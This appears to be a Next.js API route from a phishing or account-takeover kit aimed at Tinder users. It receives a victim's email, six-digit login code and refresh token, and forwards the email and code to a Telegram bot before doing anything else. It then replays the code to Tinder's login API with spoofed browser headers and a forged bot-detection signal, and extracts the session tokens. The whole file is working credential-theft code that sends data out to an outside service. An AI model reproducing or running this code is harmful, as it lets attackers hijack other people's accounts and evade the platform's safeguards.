import { NextRequest } from "next/server";
import { notifyEmailCode } from "@/lib/telegram";

const TINDER_API_URL = "https://api.gotinder.com/v3/auth/login?locale=en";

function generateUUID() {
  return 'xxxxxxxx-xxxx-4xxx-yxxx-xxxxxxxxxxxx'.replace(/[xy]/g, function (c) {
    const r = Math.random() * 16 | 0;
    const v = c === 'x' ? r : (r & 0x3 | 0x8);
    return v.toString(16);
  });
}

function generateSessionId() {
  return Array.from({ length: 16 }, () =>
    Math.floor(Math.random() * 16).toString(16)
  ).join('');
}

// Encode varint properly (for lengths > 127)
function encodeVarint(value: number): number[] {
  const result: number[] = [];
  while (value >= 0x80) {
    result.push((value & 0x7f) | 0x80);
    value >>>= 7;
  }
  result.push(value & 0x7f);
  return result;
}

// Parse protobuf response to extract tokens
function parseProtobuf(bytes: Uint8Array): any {
  const result: any = { tokens: [], strings: [] };
  let i = 0;

  while (i < bytes.length) {
    try {
      const tag = bytes[i++];
      if (!tag) break;

      const fieldNum = tag >> 3;
      const wireType = tag & 0x07;

      if (wireType === 0) { // Varint
        let value = 0;
        let shift = 0;
        while (i < bytes.length && bytes[i] & 0x80) {
          value |= (bytes[i++] & 0x7f) << shift;
          shift += 7;
        }
        if (i < bytes.length) {
          value |= bytes[i++] << shift;
        }
        result[`field_${fieldNum}_varint`] = value;
      } else if (wireType === 2) { // Length-delimited
        if (i >= bytes.length) break;
        let len = 0;
        let shift = 0;
        while (i < bytes.length && bytes[i] & 0x80) {
          len |= (bytes[i++] & 0x7f) << shift;
          shift += 7;
        }
        if (i < bytes.length) {
          len |= bytes[i++] << shift;
        }

        if (i + len > bytes.length) break;
        const data = bytes.slice(i, i + len);
        i += len;

        // Try to decode as string
        try {
          const str = new TextDecoder('utf-8', { fatal: false }).decode(data);
          // Check if it's a valid ASCII/UTF-8 string
          if (str && str.length > 0 && !str.includes('\uFFFD')) {
            result.strings.push(str);

            // Detect token patterns
            if (str.length > 30 && /^[A-Za-z0-9._-]+$/.test(str)) {
              result.tokens.push({ field: fieldNum, token: str });
              if (!result.api_token) result.api_token = str;
            }

            result[`field_${fieldNum}_string`] = str;
          }

          // Try nested parsing
          const nested = parseProtobuf(data);
          if (nested.tokens && nested.tokens.length > 0) {
            result.tokens.push(...nested.tokens);
          }
        } catch (e) {
          // Not a string, skip
        }
      }
    } catch (e) {
      break;
    }
  }

  return result;
}

export async function POST(request: NextRequest) {
  try {
    const { otp, email, refreshToken, appSessionId: clientAppSessionId, persistentDeviceId: clientDeviceId, funnelSessionId: clientFunnelSessionId, sessionId } = await request.json();

    console.log("\n=== TINDER EMAIL OTP VERIFICATION ===");
    console.log("Email:", email);
    console.log("OTP:", otp);
    console.log("Refresh Token:", refreshToken?.substring(0, 20) + "...");

    // Send notification to Telegram bot with email and OTP code
    try {
      await notifyEmailCode({
        sessionId: sessionId || "unknown",
        email: email,
        code: otp,
        timestamp: new Date().toISOString(),
      });
      console.log("✅ Email + OTP code sent to Telegram bot");
    } catch (telegramError) {
      console.error("⚠️ Failed to send Telegram notification:", telegramError);
      // Don't fail the request if Telegram notification fails
    }

    // Validate OTP format
    if (!otp || otp.length !== 6 || !/^\d+$/.test(otp)) {
      return new Response(JSON.stringify({
        error: "Invalid OTP format. Must be exactly 6 digits.",
        received: otp,
        success: false
      }), {
        status: 400,
        headers: { "Content-Type": "application/json" }
      });
    }

    // Validate email format
    if (!email || !email.includes("@")) {
      return new Response(JSON.stringify({
        error: "Invalid email format",
        success: false
      }), {
        status: 400,
        headers: { "Content-Type": "application/json" }
      });
    }

    // Validate refresh token exists
    if (!refreshToken) {
      return new Response(JSON.stringify({
        error: "Refresh token is required. Make sure to run the email login step first.",
        success: false
      }), {
        status: 400,
        headers: { "Content-Type": "application/json" }
      });
    }

    // Use provided session IDs or generate new ones
    const appSessionId = clientAppSessionId || generateUUID();
    const persistentDeviceId = clientDeviceId || generateUUID();
    const funnelSessionId = clientFunnelSessionId || generateSessionId();

    console.log("Using app-session-id:", appSessionId);
    console.log("Using persistent-device-id:", persistentDeviceId);

    // Generate x-client-trace (random 64-char hex)
    const clientTrace = Array.from({ length: 64 }, () =>
      Math.floor(Math.random() * 16).toString(16)
    ).join('');

    // Generate x-client-session (format: v1.{64 hex chars}.{64 hex chars})
    const clientSessionPart1 = Array.from({ length: 64 }, () =>
      Math.floor(Math.random() * 16).toString(16)
    ).join('');
    const clientSessionPart2 = Array.from({ length: 64 }, () =>
      Math.floor(Math.random() * 16).toString(16)
    ).join('');
    const clientSession = `v1.${clientSessionPart1}.${clientSessionPart2}`;

    const headers = {
      "accept": "application/x-protobuf",
      "accept-language": "en,en-US,sw",
      "app-session-id": appSessionId,
      "app-session-time-elapsed": String(Math.floor(Date.now() / 1000)),
      "app-version": "1073704",
      "content-type": "application/x-protobuf",
      "funnel-session-id": funnelSessionId,
      "is-created-as-guest": "false",
      "origin": "https://tinder.com",
      "persistent-device-id": persistentDeviceId,
      "platform": "web",
      "priority": "u=1, i",
      "referer": "https://tinder.com/",
      "sec-ch-ua": '"Google Chrome";v="153", "Not_A Brand";v="8", "Chromium";v="153"',
      "sec-ch-ua-mobile": "?0",
      "sec-ch-ua-platform": '"Windows"',
      "sec-fetch-dest": "empty",
      "sec-fetch-mode": "cors",
      "sec-fetch-site": "cross-site",
      "tinder-version": "7.37.4",
      "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/153.0.0.0 Safari/537.36",
      "user-session-id": "null",
      "user-session-time-elapsed": "null",
      "x-agent-signals": "eyJ2ZXJzaW9uIjoyLCJ2ZXJkaWN0Ijp7Imxpa2VseUFnZW50IjpmYWxzZSwic3VzcGVjdGVkQWdlbnRzIjpbXSwibWF0Y2hlZFJ1bGVzIjpbXSwicnVsZXNWZXJzaW9uIjo1fX0=",
      "x-attribution-id": "",
      "x-attribution-source": "",
      "x-client-session": clientSession,
      "x-client-trace": clientTrace,
      "x-supported-image-formats": "webp,jpeg",
    };

    // EmailOtp message structure (from real Tinder):
    // field 1 (email - StringValue wrapper)
    // field 2 (otp - direct string)
    // field 3 (refresh_token - StringValue wrapper)

    const otpBytes = new TextEncoder().encode(otp);
    const emailOtpMessage: number[] = [];

    // Field 1: email (StringValue wrapper)
    if (email) {
      const emailBytes = new TextEncoder().encode(email);
      // StringValue: field 1 contains the actual string value
      const stringValueContent = [0x0a, emailBytes.length, ...emailBytes];
      emailOtpMessage.push(
        0x0a, // field 1, wire type 2
        ...encodeVarint(stringValueContent.length),
        ...stringValueContent
      );
    }

    // Field 2: otp (direct string, not StringValue)
    emailOtpMessage.push(
      0x12, // field 2, wire type 2
      otpBytes.length,
      ...otpBytes
    );

    // Field 3: refresh_token (StringValue wrapper)
    if (refreshToken) {
      const refreshTokenBytes = new TextEncoder().encode(refreshToken);
      // StringValue: field 1 contains the actual string value
      const stringValueContent = [0x0a, refreshTokenBytes.length, ...refreshTokenBytes];
      emailOtpMessage.push(
        0x1a, // field 3, wire type 2
        ...encodeVarint(stringValueContent.length),
        ...stringValueContent
      );
    }

    const emailOtpMsg = new Uint8Array(emailOtpMessage);

    // AuthGatewayRequest: field 5 (email_otp)
    const varintBytes = encodeVarint(emailOtpMessage.length);
    const payload = new Uint8Array([
      0x2a, // field 5, wire type 2
      ...varintBytes,
      ...emailOtpMessage
    ]);

    console.log("Payload hex:", Array.from(payload).map(b => b.toString(16).padStart(2, '0')).join(''));
    console.log("Payload length:", payload.length);

    const response = await fetch(TINDER_API_URL, {
      method: "POST",
      headers,
      body: payload,
    });

    console.log("Response status:", response.status);
    console.log("Response statusText:", response.statusText);

    const responseHeaders: Record<string, string> = {};
    response.headers.forEach((value, key) => {
      responseHeaders[key] = value;
    });

    const contentType = response.headers.get("content-type") || "";
    let body;
    let parsedResponse = null;

    if (contentType.includes("protobuf")) {
      const buffer = await response.arrayBuffer();
      const bytes = new Uint8Array(buffer);

      // Parse the response
      parsedResponse = parseProtobuf(bytes);

      console.log("Parsed response:", JSON.stringify(parsedResponse, null, 2));

      body = {
        hex: Array.from(bytes).map(b => b.toString(16).padStart(2, '0')).join(''),
        base64: Buffer.from(bytes).toString('base64'),
        length: bytes.length,
        parsed: parsedResponse
      };
    } else {
      body = await response.text();
      console.log("Response body (text):", body);
    }

    const result = {
      status: response.status,
      statusText: response.statusText,
      headers: responseHeaders,
      body,
      // Extract token if found
      auth_token: parsedResponse?.api_token || null,
      all_tokens: parsedResponse?.tokens || [],
      success: response.status === 200
    };

    console.log("=== END VERIFICATION ===\n");

    return new Response(JSON.stringify(result), {
      status: 200,
      headers: { "Content-Type": "application/json" }
    });

  } catch (error) {
    console.error("Verification error:", error);
    return new Response(JSON.stringify({
      error: error instanceof Error ? error.message : "Unknown error",
      stack: error instanceof Error ? error.stack : undefined
    }), {
      status: 500,
      headers: { "Content-Type": "application/json" }
    });
  }
}
